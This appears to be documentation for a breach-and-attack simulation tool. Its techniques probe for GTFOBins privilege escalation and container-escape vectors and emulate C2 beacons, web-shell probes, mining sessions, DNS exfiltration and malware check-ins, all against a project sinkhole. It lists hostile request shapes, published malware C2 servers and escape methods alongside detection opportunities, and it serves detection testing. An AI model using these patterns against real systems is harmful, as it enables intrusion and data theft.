## PRIVILEGE ESCALATION - GTFOBins Integration

### T1548-GTFOBINS - GTFOBins Privilege Escalation Probe

**Attribution:** Based on GTFOBins (gtfobins.github.io), Traitor (liamg/traitor), and LinPEAS (carlospolop/PEASS-ng)

Description:  
Comprehensive read-only probe of 100+ GTFOBins binaries with sudo permission parsing and SUID bit detection. Identifies exploitable privilege escalation vectors without performing actual exploitation.

GTFOBins categories scanned (100+ binaries):

| Category | Example Binaries | Escape Method |
|----------|------------------|---------------|
| Direct shells | ash, bash, sh, zsh, dash, ksh | Direct shell spawn |
| Interactive escape | less, more, man, ftp, psql | !sh / \! command |
| Editor escape | vim, vi, nano, emacs, ed | :shell / !/bin/sh |
| Scripting | python, perl, ruby, php, lua, node | os.system() / exec |
| Text processing | awk, gawk, sed, find, xargs | System/exec calls |
| Environment wrappers | env, nice, nohup, time, timeout | Shell spawn wrapper |
| Package managers | apt, dpkg, pip, gem, npm | Changelog/install escape |
| Compilers | gcc, make, cmake | Wrapper execution |
| Network tools | nmap, socat, wget, curl | Script/write execution |
| Container tools | docker, kubectl, lxc | Container mount escape |
| System utilities | systemctl, journalctl, git | Pager escape (PAGER=) |
| Archive tools | tar, zip, 7z | Checkpoint/action exec |
| Capabilities | setcap, getcap, capsh | Capability manipulation |

How it works:
1. Loads database of 100+ GTFOBins entries with escape methods
2. Scans /usr/bin, /usr/sbin, /bin, /sbin, /usr/local/bin for installed binaries. One that another user can change, or that a link another user can change leads to, is reported as such and never run
3. Parses sudo -l -n output to identify sudo-allowed commands
4. Detects SUID binaries via find -perm -4000 in each directory
5. Cross-references installed binaries against GTFOBins database
6. Reports exploitable vectors with escape commands (does NOT execute)
7. Starts each binary it can use with harmless options (`--version`, then `--help` or a command that only prints), unless `generate_telemetry=false`. `cpan` is reported and never started: it has no option that only prints
8. Generates comprehensive report with severity assessment

Commands executed:
```bash
sudo -l -n                                    # Parse sudo permissions
find /usr/bin -perm -4000 -type f            # Find SUID binaries
find /usr/sbin -perm -4000 -type f
find /bin -perm -4000 -type f
find /sbin -perm -4000 -type f
find /usr/local/bin -perm -4000 -type f
```

Parameters:
- `check_sudo`: Whether to check sudo permissions (default: true)
- `check_suid`: Whether to scan for SUID binaries (default: true)
- `generate_telemetry`: Start the binaries found with harmless options to generate telemetry (default: `true`)

Artefacts:
- GTFOBins probe results file (cleaned up automatically)

Detection opportunities:
- sudo -l enumeration attempts
- find commands with -perm -4000 (SUID search)
- Sequential stat/access to multiple system binaries
- Pattern of privilege escalation reconnaissance
- Reading of /etc/sudoers or sudo cache
- File creation containing escalation findings

## PRIVILEGE ESCALATION - Container Escape: Advanced Breakout Techniques

### T1611-BREAKOUT - Advanced Container Breakout Vectors

**Attribution:** Based on deepce, Unit42 research, LinPEAS, and CDK container exploitation toolkit

Description:  
READ-ONLY analysis of kernel-level container breakout vectors. Probes core_pattern, binfmt_misc handlers, uevent_helper, and related kernel parameters for escape potential. Uses permission checks (stat, access) to detect writability without modification.

How it works:
1. Core Pattern Analysis:
   - Reads /proc/sys/kernel/core_pattern to check core dump handling
   - Detects pipe handlers (|/path/to/handler) that could enable code execution
   - Checks write permissions via stat() without modifying
   - Queries sysctl kernel.core_pattern for verification
2. Binfmt_misc Analysis:
   - Checks if /proc/sys/fs/binfmt_misc is mounted
   - Reads /proc/sys/fs/binfmt_misc/status
   - Checks register file permissions for handler injection potential
   - Lists existing handlers via ls -la
3. Uevent Helper Analysis:
   - Reads /sys/kernel/uevent_helper content
   - Checks permissions for potential exploitation
4. Additional Kernel Vectors:
   - Reads /proc/sys/kernel/modprobe (module loader path)
   - Reads /proc/sys/kernel/hotplug (hotplug helper)
   - Reads /proc/sys/kernel/sysrq (magic SysRq status)

Commands executed:
```bash
cat /proc/sys/kernel/core_pattern
sysctl kernel.core_pattern
ls -la /proc/sys/fs/binfmt_misc
cat /proc/sys/fs/binfmt_misc/status
cat /sys/kernel/uevent_helper
cat /proc/sys/kernel/modprobe
cat /proc/sys/kernel/hotplug
cat /proc/sys/kernel/sysrq
```

Parameters:
- `output_dir`: Directory for output files (default: /tmp/signalbench_breakout)
- `test_core_pattern`: Analyse core_pattern configuration (default: true)
- `test_binfmt`: Analyse binfmt_misc handlers (default: true)
- `test_uevent`: Analyse uevent_helper settings (default: true)

Artefacts:
- Breakout analysis report (cleaned up automatically)

Detection opportunities:
- Reads of /proc/sys/kernel/core_pattern
- sysctl queries for kernel.core_pattern
- Directory listing of /proc/sys/fs/binfmt_misc
- Access to /sys/kernel/uevent_helper
- Reads of kernel modprobe/hotplug paths
- CAP_SYS_ADMIN capability checks
- Stat calls on kernel tunable paths

### T1611-CVE - Runtime CVE Vulnerability Check

**Attribution:** Based on LinPEAS, Traitor, and deepce vulnerability checks

Description:  
Checks for known container runtime vulnerabilities including CVE-2019-5736 (runc /proc/self/exe overwrite), CVE-2020-15257 (containerd abstract socket hijacking), CVE-2022-0847 (Dirty Pipe), and CVE-2016-5195 (Dirty COW). Performs version detection and vulnerability assessment without exploitation.

CVEs checked:

| CVE | Component | Vulnerable Versions | Description |
|-----|-----------|---------------------|-------------|
| CVE-2019-5736 | runc | < 1.0.0-rc6 | Container escape via /proc/self/exe overwrite |
| CVE-2020-15257 | containerd | < 1.3.9, 1.4.x < 1.4.3 | Abstract socket hijacking escape |
| CVE-2022-0847 | Kernel | 5.8 - 5.16.11 | Dirty Pipe arbitrary file overwrite |
| CVE-2016-5195 | Kernel | < 4.8.3 | Dirty COW copy-on-write race condition |

How it works:
1. Checks runc version at /usr/bin/runc, /usr/sbin/runc, /usr/local/bin/runc
2. Parses version to detect CVE-2019-5736 vulnerable versions
3. Checks containerd version for CVE-2020-15257
4. Parses kernel version for Dirty Pipe and Dirty COW vulnerabilities. A distribution's kernel (`5.15.0-91-generic`) in the affected range is reported as [INFO], not as vulnerable: its number does not say whether the fix was backported
5. Queries Docker daemon version
6. Reports [VULNERABLE], [SAFE] or (cannot tell) [INFO] for each component
7. Generates comprehensive vulnerability report

Commands executed:
```bash
runc --version
containerd --version
uname -r
cat /proc/version
docker version --format "{{.Server.Version}}"
```

Parameters:
- `output_dir`: Directory for output files (default: /tmp/signalbench_cve)

Artefacts:
- CVE check results log (cleaned up automatically)

Detection opportunities:
- Version enumeration commands (runc --version, containerd --version)
- Kernel version enumeration (uname -r, /proc/version access)
- Docker daemon queries
- Sequential runtime version checks
- CVE reconnaissance patterns

### T1611-NS - Namespace Escape Detection

Description:  
Probes Linux namespace isolation boundaries to detect shared namespaces between container and host. Compares namespace inodes between current process and init (PID 1) to identify escape vectors.

Namespaces checked:
- cgroup - Control group namespace
- ipc - Inter-process communication namespace
- mnt - Mount namespace (most critical for escape)
- net - Network namespace
- pid - Process ID namespace
- user - User namespace
- uts - UTS (hostname) namespace

How it works:
1. Reads namespace symlinks from /proc/self/ns/* for current process
2. Reads namespace symlinks from /proc/1/ns/* for init (PID 1)
3. Extracts and compares inode numbers from symlink targets
4. Identifies shared namespaces (same inode = shared with host)
5. If PID namespace shared, attempts nsenter to demonstrate access
6. Lists namespace details via ls -la
7. Reports escape vectors based on shared namespaces

Commands executed:
```bash
readlink /proc/self/ns/{cgroup,ipc,mnt,net,pid,user,uts}
readlink /proc/1/ns/{cgroup,ipc,mnt,net,pid,user,uts}
ls -la /proc/self/ns
nsenter --target 1 --pid -- ps aux   # If PID namespace shared
```

Parameters:
- `output_dir`: Directory for output files (default: /tmp/signalbench_ns)

Artefacts:
- Namespace enumeration results (cleaned up automatically)
- Host process list if escape succeeds (cleaned up automatically)

Detection opportunities:
- Reading /proc/self/ns/* and /proc/1/ns/* symlinks
- Namespace inode comparisons
- nsenter execution targeting PID 1
- ls commands on /proc/self/ns directory
- Capability enumeration for namespace operations

## COMMAND AND CONTROL - IOC-Based Detection

T1071-IOC-HTTP, -STRATUM, -ASYNCRAT and -DNS each run one part of the earlier single T1071-IOC technique, which is no longer registered. `signalbench suite c2-framework-profiling` runs them in sequence, followed by T1572-SOFTETHER. The other T1071-IOC-* techniques are the [malware check-ins](#command-and-control---malware-check-ins).

### T1071-IOC-HTTP - Suspicious Domain Connections - HTTP C2 Framework Profiling

Description:  
HTTP C2 framework profiling across 20 suspicious domains via the sinkhole. Eleven of the domains carry a C2 framework profile whose requests go to the sinkhole's port 4444 with the domain in the Host header: PoshC2, Sliver, Cobalt Strike (Snort sids 63772/65446/300048/54175/54182/56616 plus the /track Razy beacon), AdaptixC2 BEACON, PowerShell Empire, Mythic, Havoc, Metasploit/Meterpreter, BabyShark, dnscat2 over HTTP and a web shell probe. The other nine are fetched once with a plain curl. Every tested domain is also looked up in DNS.

Targets (in run order):

| Target | Reason | Framework profile |
|--------|--------|-------------------|
| signalbench-c2-test.tk | Suspicious TLD (.tk) | Metasploit/Meterpreter |
| signalbench-malware.ru | Suspicious TLD (.ru) | Cobalt Strike |
| signalbench-backdoor.cn | Suspicious TLD (.cn) | PoshC2 |
| signalbench-rat.xyz | Suspicious TLD (.xyz) | Sliver |
| signalbench-payload.top | Suspicious TLD (.top) | AdaptixC2 |
| xk8f2m9p3q.t1071.signalbench.sigre.xyz | DGA-like pattern | - |
| a1b2c3d4e5f6.t1071.signalbench.sigre.xyz | DGA-like pattern | - |
| q9w8e7r6t5.t1071.signalbench.sigre.xyz | DGA-like pattern | - |
| update.signalbench-services.com | Update masquerading | BabyShark |
| cdn.signalbench-delivery.net | CDN masquerading | Web shell probe |
| api.signalbench-auth.io | API masquerading | dnscat2 (HTTP tunnel) |
| n7v3x8q2z1.t1071.signalbench.sigre.xyz | DGA-like pattern | - |
| k4p9m2r7w5.t1071.signalbench.sigre.xyz | DGA-like pattern | - |
| h6t1s4b8j3.t1071.signalbench.sigre.xyz | DGA-like pattern | - |
| signalbench.onion.link | Tor proxy pattern | - |
| pool.signalbench-mining.com | Mining pool pattern | - |
| stratum.signalbench-crypto.net | Stratum protocol pattern | - |
| signalbench-mythic.pw | Mythic C2 pattern (.pw TLD) | Mythic |
| signalbench-havoc.cc | Havoc C2 pattern (.cc TLD) | Havoc |
| signalbench-empire.net | PowerShell Empire C2 listener (.net masquerade) | PowerShell Empire |

How it works:
1. Resolves the sinkhole IP from `sinkhole.signalbench.sigre.xyz` through the system resolver (fallback `198.135.184.22`, on which the framework requests are logged as sent rather than answered)
2. As root: appends a block between `# SIGNALBENCH-T1071-IOC-START` and `# SIGNALBENCH-T1071-IOC-END` to /etc/hosts mapping the 14 domains outside `*.sigre.xyz` to the sinkhole IP (written to a new `/etc/.hosts.signalbench.<random>`, then renamed over /etc/hosts, whose mode, owner, SELinux label and ACL are kept); a block already present is left as it is. Where /etc/hosts cannot be replaced, as in a container, the run goes on without the block
3. Not root: one of those 14 domains is tested only if `getent hosts <domain>` returns the sinkhole IP; the rest are skipped and listed at the end with the /etc/hosts lines that would enable them. /etc/hosts is not changed
4. Sends each framework profile's requests to `http://<sinkhole>:4444` with `Host: <domain>`:
   - PoshC2 (signalbench-backdoor.cn): 10 POSTs to `/news.php`, each with `Cookie: SessionID=<base64url of the variant's first 16 bytes>`, `X-Requested-With: XMLHttpRequest`, `Content-Type: application/octet-stream` and a 1500-byte body (a 20-byte JPEG JFIF header, the 40-byte variant from `POSHC2_VARIANTS`, random fill); then a TLS 1.2 handshake to the sinkhole's port 443 with SNI `signalbench-backdoor.cn` (`openssl s_client -tls1_2 -brief`), labelled in the output as the PoshC2 certificate (CN=P18055077)
   - Sliver (signalbench-rat.xyz): 19 requests with the User-Agent `Mozilla/5.0 (Windows NT 10.0; WOW64; Trident/7.0; rv:11.0) like Gecko` and `Accept-Language: en-US`, every URI ending `?_=<nonce>`: 8 at the paths of Snort sids 57675-57682 (`/static/robots.txt`, `/wordpress/login.php`, ...) and 3 framework variants (`/fonts/glyphicons.woff`, `/static/keys.html`, `/img/spacer.png`) with a numeric nonce, then 8 Razy-coverage requests at un-prefixed paths (`/robots.txt`, `/wp/in.php`, `/api.php`, ...) with a 16-hex nonce. Some carry `Cookie: PHPSESSID=<32 hex>`; none carries a body
   - Cobalt Strike (signalbench-malware.ru): GET `/get` with `Cookie: auth_tokenAB01=ABCDEFGHIJKLMNOPQRSTUVWXYZABCDEF`; GET `/oscp/beacon` with a Chrome/88 User-Agent and no Accept-Encoding or Accept-Language header; POST `/submit.php?id=1` with an 8-byte body (a 4-byte little-endian length, then `AAAA`); GET `/mPlayer`; GET then POST `/compatible?id=<uuid>`, the POST's body `data=<base64 of the uuid>&from=0`; POST `/track` with a JSON body carrying `locale`, `channel`, `addon`, `cli` and `l-monitor` keys
   - Havoc (signalbench-havoc.cc): GET `/js/jquery-3.6.4.min.js?id=<8 hex>&hash=<8 hex>` with a `Server: Apache` request header; POST `/Collectors/3.0/settings/mail/` with a 16-byte body carrying `DE AD BE EF` at bytes 4-7 and `00 00 00 20` at bytes 8-11; POST `/Collectors/3.0/events/mail/` with `B1 6B 00 B5` at bytes 4-7
   - Web shell probe (cdn.signalbench-delivery.net): GET `/uploads/files/shell.php?cmd=id`; GET `/wp-content/plugins/backup/shell.php` with base64 `z0`, `z1` and `z2` parameters; GET `/app/webroot/files/update.aspx?codes=base64&clazz=SolarWinds.Orion&method=TestMethod&args=whoami`; POST `/cgi-bin/php.cgi` with the form body `cmd=id&passwd=../../../etc/passwd`
   - The other six send one request to port 4444 and, where the profile has one, a follow-up to the sinkhole's port 80:
     - Metasploit/Meterpreter (signalbench-c2-test.tk): POST `/aFzBt` with the body `RECV`, `Cookie: TotallySafeC2=AAAAAAAAAAAAAAAA` and the User-Agent `Mozilla/4.0 (compatible; MSIE 6.1; Windows NT)`; follow-up GET `/dEpOq`
     - AdaptixC2 (signalbench-payload.top): POST `/uri.php` with `X-Beacon-Id: <16 hex>`, the Firefox 20 User-Agent `Mozilla/5.0 (Windows NT 6.2; rv:20.0) Gecko/20121202 Firefox/20.0` and a body shaped as BEACON's `[4-byte LE size][RC4 ciphertext][16-byte RC4 key]` (size 96, random bytes); follow-up POST `/endpoint/api` with `X-App-Id` and the same body
     - PowerShell Empire (signalbench-empire.net): GET `/admin/get.php` with `Cookie: session=<base64 of a RoutingPacket-shaped 44 bytes: 12-byte nonce, 32-byte block>` and the User-Agent `Mozilla/5.0 (Windows NT 6.1; WOW64; Trident/7.0; rv:11.0) like Gecko`; follow-up POST `/login/process.php` with the same cookie and an empty body
     - BabyShark (update.signalbench-services.com): GET `/momyshark?key=b4bysh4rk` with a Chrome/70 User-Agent; the follow-up repeats it with the result in the User-Agent, `<User-Agent> | L2hvbWUvdXNlcgo= | 1`
     - dnscat2 (api.signalbench-auth.io): POST `/api/auth/validate` with the User-Agent `Go-http-client/1.1`, `X-Session-ID: <uuid>`, `X-Packet-Index: 0` and 16 bytes of `0x01`; follow-up with `X-Packet-Index: 1` and 16 bytes of `0x02`
     - Mythic (signalbench-mythic.pw): GET `/api/v1/agent?JhY3Rpb24iOi=<base64 of a uuid and {"action":"get_tasking",...}>` with `Cookie: aC2token=<32 hex>` and a Chrome/120 User-Agent; no follow-up
5. Pauses 2 seconds after the PoshC2, Sliver, Cobalt Strike and Havoc sequences
6. Fetches each domain without a profile once (`curl http://<domain>`), the three outside `*.sigre.xyz` pinned to the sinkhole IP with `--resolve`. No request of this technique uses a proxy (`--noproxy '*'`): a proxy would resolve the names itself
7. Looks every tested domain up with dig (the native resolver when dig is absent)
8. Logs each outcome and prints a summary: connections, ok, failed, skipped. The run is `FAILED` when no connection got an answer, except where the sinkhole's name does not resolve: then the requests go to the fallback address, no answer is expected, and it is `EXECUTED`

Commands executed:
```bash
getent hosts {domain}
curl --noproxy '*' -s -o /dev/null -w "%{http_code},%{time_total},%{remote_ip}" --max-time {timeout} --connect-timeout {timeout} [--resolve {domain}:80:{sinkhole_ip}] http://{domain}
dig +short +time=1 +tries=1 {domain}
openssl s_client -connect <sinkhole_ip>:443 -tls1_2 -brief -servername signalbench-backdoor.cn </dev/null
```

Parameters:
- `log_file`: Path to save connection log (default: /tmp/signalbench_t1071_http.log)
- `timeout`: Connection timeout in seconds (default: 3)

Artefacts:
- Connection log at the configured log_file path (removed at cleanup)
- The /etc/hosts marker block (root only, when this run added it; removed at cleanup, and on an error)

Cleanup:
- As root, removes the marker block from /etc/hosts, if this run added it, in one rename. With one of the two markers missing it changes nothing, and the cleanup fails naming the lines to remove by hand
- Removes the log

Detection opportunities:
- DNS queries to suspicious TLDs (.tk, .ru, .cn, .xyz, .top, .pw, .cc) and DGA-like names
- Connections to port 4444 with C2 HTTP fingerprints: PoshC2 `SessionID=` cookie on a POST to /news.php; Sliver `PHPSESSID` cookie with the Trident/7.0 "like Gecko" User-Agent and a `?_=` URI; Cobalt Strike `auth_token` cookie, /oscp/, binary /submit.php?id= POST, /mPlayer, /compatible?id=, /track JSON; Havoc DEADBEEF/B16B00B5 binary POST bodies and the jquery GET with a `Server: Apache` request header; AdaptixC2 `X-Beacon-Id` header; Empire RoutingPacket `session` cookie; Mythic `JhY3Rpb24iOi` base64 URI parameter
- Web shell request patterns (`shell.php?cmd=`, `z0`/`z1`/`z2` parameters, `update.aspx` with `clazz=SolarWinds.Orion`, `/cgi-bin/php.cgi` with `../../../etc/passwd`)
- BabyShark `/momyshark?key=` with a pipe-delimited User-Agent; dnscat2 over HTTP as `Go-http-client/1.1` binary POSTs with `X-Session-ID`
- Root mode: an /etc/hosts rewrite mapping many unrelated domains to one address

### T1071-IOC-STRATUM - Suspicious Domain Connections - Stratum Mining Protocol Simulation

Description:  
Simulates Stratum v1 cryptocurrency mining sessions to trigger mining-pool network detections. Connects to pool.signalbench-mining.com and stratum.signalbench-crypto.net on ports 3333 and 4444 (four sessions) and runs the full Stratum JSON-RPC exchange on each for at least 5 seconds, long enough for a firewall that identifies applications to classify the traffic (Palo Alto App-ID: `stratum-mining`).

How it works:
1. Resolves the sinkhole IP as T1071-IOC-HTTP does; as root, adds the same /etc/hosts marker block (shared with T1071-IOC-HTTP, and left as it is if present)
2. For each mining host, checks with `getent hosts` whether it resolves to the sinkhole IP: if it does, connects by name; if not, connects to the sinkhole IP directly (nothing is skipped). The TCP connect is bounded to 3 seconds
3. On each connection (newline-framed JSON-RPC; each write bounded to 2 seconds, each read to about 2 seconds):
   1. Sends `mining.subscribe` (`signalbench/<version>`, e.g. `signalbench/1.11.1`); reads the subscribe result, `mining.set_difficulty` and `mining.notify`, taking the job id from the notify (`sb00` if none)
   2. Sends `mining.authorize` (`signalbench.worker1` / `x`); reads the result, difficulty and notify; answers `client.get_version` with `signalbench/<version>` if the server asked for it
   3. Sends four `mining.submit` rounds 1 second apart (worker, job id, extranonce2 `00000000`, ntime `00000001`, random nonce), taking each next job id from the server's notify or, if none came, `sb02` to `sb05`
   4. Sends `mining.ping` and reads the reply
   5. Sleeps until 5 seconds have passed since the connect
4. Logs refused and timed-out connections as such; no shell command is run. The run is `FAILED` when none connected

Parameters:
- `log_file`: Path to save session log (default: /tmp/signalbench_t1071_stratum.log)

Artefacts:
- Session log at the configured log_file path (removed at cleanup)
- The /etc/hosts marker block (root only, when this run added it; removed at cleanup as T1071-IOC-HTTP does)

Detection opportunities:
- Outbound TCP connections to ports 3333 or 4444 carrying Stratum JSON-RPC (mining.subscribe, mining.authorize, mining.submit, mining.ping)
- Palo Alto App-ID classification as stratum-mining after the 5-second dwell
- Lookups of mining-pool-like names (pool.*, stratum.*)

### T1071-IOC-ASYNCRAT - Suspicious Domain Connections - AsyncRAT TLS Certificate Simulation

Description:  
Initiates a TLS 1.2 handshake to the sinkhole's port 8888 with `openssl s_client`. The sinkhole presents a self-signed certificate with CN=AsyncRAT Server. TLS 1.2 is required: in TLS 1.3 the Certificate message is encrypted, making the CN= IOC invisible to inline inspection without full TLS decryption; `-tls1_2` keeps the Certificate in plaintext on the wire. SNI is set to asyncrat.signalbench.local.

How it works:
1. Resolves the sinkhole IP from `sinkhole.signalbench.sigre.xyz` (fallback `198.135.184.22`); /etc/hosts is not touched
2. Runs the handshake, bounded to the timeout plus 2 seconds, and logs the certificate line openssl prints. The result is `PARTIAL` when it was not completed (refused, filtered, too slow) and `UNAVAILABLE`, with nothing sent, when openssl is not installed

Commands executed:
```bash
openssl s_client -connect <sinkhole_ip>:8888 -tls1_2 -brief -servername asyncrat.signalbench.local </dev/null
```

Parameters:
- `log_file`: Path to save connection log (default: /tmp/signalbench_t1071_asyncrat.log)
- `timeout`: Connection timeout in seconds (default: 3)

Artefacts:
- Connection log at the configured log_file path (removed at cleanup)

Detection opportunities:
- Outbound TLS connections to the non-standard port 8888
- A TLS 1.2 handshake whose server certificate carries CN=AsyncRAT Server (visible to inline inspection without SSL decryption)

### T1071-IOC-DNS - Suspicious Domain Connections - Malware DNS Probe Simulation

Description:  
Sends raw UDP/53 DNS probes to the sinkhole IP from one UDP socket: a dnscat2 tunnel-initialisation packet, two Cobalt Strike DNS beacons, and a T1048-style high-volume exfiltration burst. No reply is read; the outbound packets are the telemetry.

How it works:
1. Resolves the sinkhole IP from `sinkhole.signalbench.sigre.xyz` (fallback `198.135.184.22`); /etc/hosts is not touched and no shell command is run
2. dnscat2 tunnel init (78 bytes): transaction ID `00 01`, RD set, one question whose first label is 60 bytes (`0x3C`) beginning `dcat2!command` (`!command` at bytes 18-25 of the packet) and padded with `A`, QTYPE A. Targets the snort3-malware-cnc.rules MALWARE-CNC dnscat2 DNS tunneling channel initialization rule
3. Cobalt Strike DNS beacons (27 bytes each): QNAME `aaa.stage`, sent as QTYPE A (sid 45906), then TXT (sid 45907)
4. High-volume burst: 120 queries at 10 per second (about 12 seconds), alternating A and TXT, each for `<l1>.<l2>.<l3>.t1048.signalbench.sigre.xyz` with three 60-character URL-safe-base64 labels of 45 random bytes each: 135 bytes a query, 16,200 bytes in all, clearing the >15 KB single-domain exfiltration threshold

Parameters:
- `log_file`: Path to save probe log (default: /tmp/signalbench_t1071_dns.log)

Artefacts:
- Probe log at the configured log_file path (removed at cleanup)

Detection opportunities:
- Raw UDP/53 packets matching the dnscat2 tunnel-init signature (78 bytes, 0x3C label length, `dcat2!command`)
- Cobalt Strike DNS A/TXT beacons with the QNAME aaa.stage (sids 45906/45907)
- High-volume DNS: 120 queries in about 12 seconds with URL-safe-base64 labels under one zone (T1048 exfiltration threshold >15 KB)

## COMMAND AND CONTROL - Malware Check-ins

Nine techniques, one for each threat, each with every method known for it, because one firewall names this method and another that one. Each sends HTTP requests in the shapes that malware uses to report to its control server, to the sinkhole's port 80, or [to another SignalBench host](#from-one-signalbench-host-to-another). First come 19 requests: the 18 check-ins with a name of the project's own in the Host header, and Volt Typhoon's again with the address it goes to there; then, in eight of the nine, the same ones once more with the [servers the malware itself used](#the-published-names), 19 requests. `signalbench suite ot-malware-check-ins` runs all nine; `signalbench suite c2-framework-profiling` runs none of them.

This is ordinary HTTP, as the malware uses it from office computers or, for VPNFilter, routers. It is not a controller protocol, and nothing here reaches or imitates a PLC: for that, see the [ATT&CK for ICS techniques](#attck-for-ics). No malware is involved, and no real data is sent.

How each of them works:
1. Resolves the sinkhole IP from `sinkhole.signalbench.sigre.xyz`, with no fallback address: when the name does not resolve, or a DNS security policy answers it with `198.135.184.22` (a third party's sinkhole, the fallback of the older T1071-IOC-* techniques) or with this host itself (`0.0.0.0`, `127.0.0.1`), nothing is sent and the run is `FAILED`. No name in a Host header, neither the technique's own under `t1071.signalbench.sigre.xyz` nor a published one, is looked up, and /etc/hosts is not touched: every connection goes to the sinkhole's address
2. Sends each request byte for byte on a socket, on its own connection, one second apart, with no shell command, curl or HTTP library. The bytes are the same in every run
3. Reads each answer until the sinkhole closes, the timeout, or 64 KiB. To three of the requests the sinkhole answers with a page rules look for: Havex's, Karagany's and Kapeka's. The others get a small neutral page, but for Volt Typhoon's second, with the address in the Host header: that one gets the sinkhole's default page, nginx's welcome page
4. Sends the check request, and if the sinkhole's own page answers it, the versions with the published names, in the same way
5. Logs each connection's source address and port (to find it in a firewall's log), the request, and the answer's status line

A check-in counts as answered only when its whole answer came back. An answer that breaks off after its status line is not counted, and is named as cut off: a firewall that blocks on the sinkhole's answer lets its first segment through. None answered is `FAILED`, some is `PARTIAL`, and each one not answered is named with the reason; a reset, or silence, is what a blocking firewall looks like. The run goes on after a check-in that was blocked. An answer other than HTTP 200 is named (a firewall's block page looks like that). Whether Havex's, Karagany's or Kapeka's page arrived is said apart from that, and so is each other check-in answered with a page that is not the one the sinkhole has for it: a sinkhole older than these techniques answers so, which is no failure to send, and so does a firewall or proxy with a page of its own, and then the check-in may not have reached the sinkhole. `--dry-run` lists the check-ins and sends nothing, not even a DNS lookup.

#### The published names

A firewall that judges the name a client asks for (its URL category, a list of bad domains and addresses) finds nothing in a name of the project's. So eight of the nine techniques send their check-ins once more with the servers the malware itself had, as the reports about it name them, in the Host header; the rest of each request is the same, byte for byte. Volt Typhoon is the ninth: the report on its User-Agent names no server. Innocent sites that were broken into and used, as most of Havex's servers were, are left out.

- A published name is text in that one header. The connection goes to the sinkhole's address like all the others. The name is never looked up, never connected to, and never a fallback
- Something on the path that forwards by the Host header instead of the address, as some proxies do, would take such a request to the real server. So a check request goes before the first one: `GET /` with `Host: signalbench.invalid`, a name that cannot exist (RFC 6761), on which such a proxy normally fails. The sinkhole answers it with a page of its own that no other server gives. Only when that page comes back whole, in an HTTP 200, are the published names sent. Otherwise none is, and the result says so and why. That is not a failure: the result is then what the technique's own check-ins came to. A sinkhole older than this answers the check request with another page, so with one the published names are never sent
- The check request has a limit. A proxy that forwards by the Host header but takes a name that does not exist to the address after all passes the check, and would then take a published name to the real server. SignalBench itself connects only to the sinkhole's address, and cannot see where something on the path takes a request from there; the project has tried this with stand-ins and knows of no product that does it. So each answer to a published name is looked at too. One that is not the sinkhole's may be the real server's: the result says so, and the rest of that technique's published names are not sent (the run is then `PARTIAL`). A reset, silence and the HTTP 403 or 503 of a block page do not end them, so a firewall that blocks in one of these ways still sees every name; one that answers with a page of its own in an HTTP 200, or with a redirect, sees only the first of each technique
- The two are counted apart: `6 of 6 answered; with published names 6 of 6`. Once the published names are sent they count like the others: when one of all the requests is not answered the run is `PARTIAL`, and the text names it, with the published name if it had one
- Here, in the console, in the log and in a dry run the names are written so that nothing turns them into a link: `www.example[.]com`, `192.0.2[.]1`. In the request itself they are whole

What a firewall may add to the alerts of each technique: its URL category for the name or address, and Palo Alto threat 14984 (Suspicious HTTP Evasion Found, Informational), for a request whose Host header names an address that is not the one connected to. The threats are those seen with the reference script, which sent the same 19 requests across a Palo Alto firewall on 2026-12-24, and the categories those the same firewall gave SignalBench's own requests on 2026-12-25:

| Published server | Technique | URL category | Palo Alto threat |
|------------------|-----------|--------------|------------------|
| `www.jklgdf789dh43[.]com` | T1071-IOC-HAVEX | malware | 13488 |
| `www.mypremierfutbol[.]com` | T1071-IOC-STUXNET | malware | 13051 |
| `www.todaysfutbol[.]com` | T1071-IOC-STUXNET | malware | 13051 |
| `46.165.222[.]28` | T1071-IOC-BLACKENERGY | medium-risk | 14984 |
| `95.143.193[.]131` | T1071-IOC-BLACKENERGY | malware | 14984 |
| `psamtek[.]cn` | T1071-IOC-BLACKENERGY | command-and-control | 12653 |
| `93.190.137[.]212` | T1071-IOC-TELEBOTS | streaming-media | 14984 |
| `95.141.37[.]3` | T1071-IOC-TELEBOTS | insufficient-content | 14984 |
| `80.233.134[.]147` | T1071-IOC-TELEBOTS | computer-and-internet-info | 14984 |
| `93.171.216[.]118` | T1071-IOC-DRAGONFLY | medium-risk | 14984 |
| `176.53.11[.]130` | T1071-IOC-DRAGONFLY | insufficient-content | 14984 |
| `184.154.150[.]66` | T1071-IOC-DRAGONFLY | malware | 30520, 14984 |
| `103.6.146[.]194` | T1071-IOC-VPNFILTER | medium-risk | 14984 |
| `toknowall[.]com` | T1071-IOC-VPNFILTER | malware | none |
| `88.80.148[.]65` | T1071-IOC-KAPEKA | malware | 14984 |
| `findupdatems[.]com` | T1071-IOC-HADES | parked | none |

The firewall stopped none of the 19. 13488 (Havex), 13051 (Stuxnet, for either name) and 12653 (BlackEnergy, the bot's request) are the Critical threats it also raised when the same requests had the server's own address in the Host header. 14984 came for each of the thirteen requests with an address, four of them with BlackEnergy's `46.165.222[.]28`, and for none of the six with a name. Eight of the sixteen servers are sorted as malware or command-and-control, so a policy on URL categories can act on Havex, Stuxnet, BlackEnergy, Dragonfly, VPNFilter and Kapeka even where no threat is raised, as with `toknowall[.]com`. SignalBench sends these requests a second or two apart, and 14984 then came once for each technique with an address, not for each request. That is what one firewall said: another may sort these servers otherwise, and so may the same one later.

#### From one SignalBench host to another

`signalbench voltron run --server <server> -t T1071-IOC-STUXNET -a <attacker> -v <victim>`

Under Voltron each goes from the attacker to the sinkhole, as standalone, unless a victim is named. With one, the same requests go to the victim: the same bytes, in the same order, a second apart, the project's names and the published ones in the Host header alike.

- The victim's device serves the attacker alone, on TCP 80, or on 10080 when it may not bind that (run its client as root). It answers these names and paths as the sinkhole does, byte for byte, its own address with the sinkhole's default page for Volt Typhoon's request, and any name it does not know as the check request: its page for `/`, a 404 for anything else. It looks no name up, passes nothing on and runs nothing
- Each request has a connection of its own, and nothing is sent on one before the device has said over the control channel that it accepted that very connection, addresses and ports. A connection that ends anywhere else, at what a port forward leads to or at a proxy that makes its own to the victim, is closed without a byte, and the rest are not opened
- A proxy that keeps both ends' addresses and ports is not seen by that. So the check request goes before the published names here too, and must bring back the device's page; the limit of that check is the one given above
- FLOW PROVEN (or FLOW PROVEN ON FALLBACK PORT, on 10080) when the device saw every connection and every request was answered with the device's own page. Otherwise NOT PROVEN, and the reason names the requests that were not: a firewall that stops one of them shows here
- The log has the same as for the sinkhole, and `--dry-run` without Voltron describes the run against the sinkhole. `timeout` is at most 6 here, so that the longest of them ends before the device does (180 s)
